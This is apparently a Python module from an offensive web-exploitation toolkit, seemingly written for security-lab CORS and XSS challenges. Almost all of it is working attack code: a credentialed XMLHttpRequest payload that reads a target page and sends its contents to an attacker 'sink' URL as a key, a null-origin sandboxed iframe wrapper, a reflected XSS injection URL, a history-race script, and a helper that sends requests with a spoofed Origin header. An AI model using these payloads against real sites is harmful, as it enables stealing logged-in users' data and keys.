from __future__ import annotations

import json
from pathlib import Path

import httpx

from ..client import Target

_DATA = Path(__file__).parent / "data"

XHR = (
    "var xhr=new XMLHttpRequest();"
    "xhr.onload=function(){{location='{sink}?key='+encodeURIComponent(this.responseText)}};"
    "xhr.open('GET','{target}',true);"
    "xhr.withCredentials=true;"
    "xhr.send();"
)
SCRIPT = "<script>{js}</script>"
IFRAME = '<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="{doc}"></iframe>'
STOCK = "http://stock.{host}/?productId=4<script>{js}%3c/script>&storeId=1"
RACE = """<script>
    var xss = "{xss}";
    if (window == top && location.search == '?race') {{
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {{
            setTimeout(function() {{
                f.onload = function() {{
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                }};
                f.contentWindow.location = '/exploit?b';
            }}, 50);
        }};
    }} else if (window == top) {{
        var w = window.open(xss);
        setTimeout(function() {{ w.location = '/exploit?race'; }}, 3000);
    }}
</script>"""


def load(name: str) -> list[str]:
    return json.loads((_DATA / f"{name}.json").read_text())


def exfil(target: str, sink: str) -> str:
    return XHR.format(target=target, sink=sink)


def null_doc(js: str) -> str:
    return IFRAME.format(doc=SCRIPT.format(js=js).replace('"', "&quot;"))


def send(url: str, path: str, spoof: str, *, session: str | None = None) -> httpx.Response:
    with Target.from_url(url, session=session) as t:
        return t.get(path, headers={"Origin": spoof})
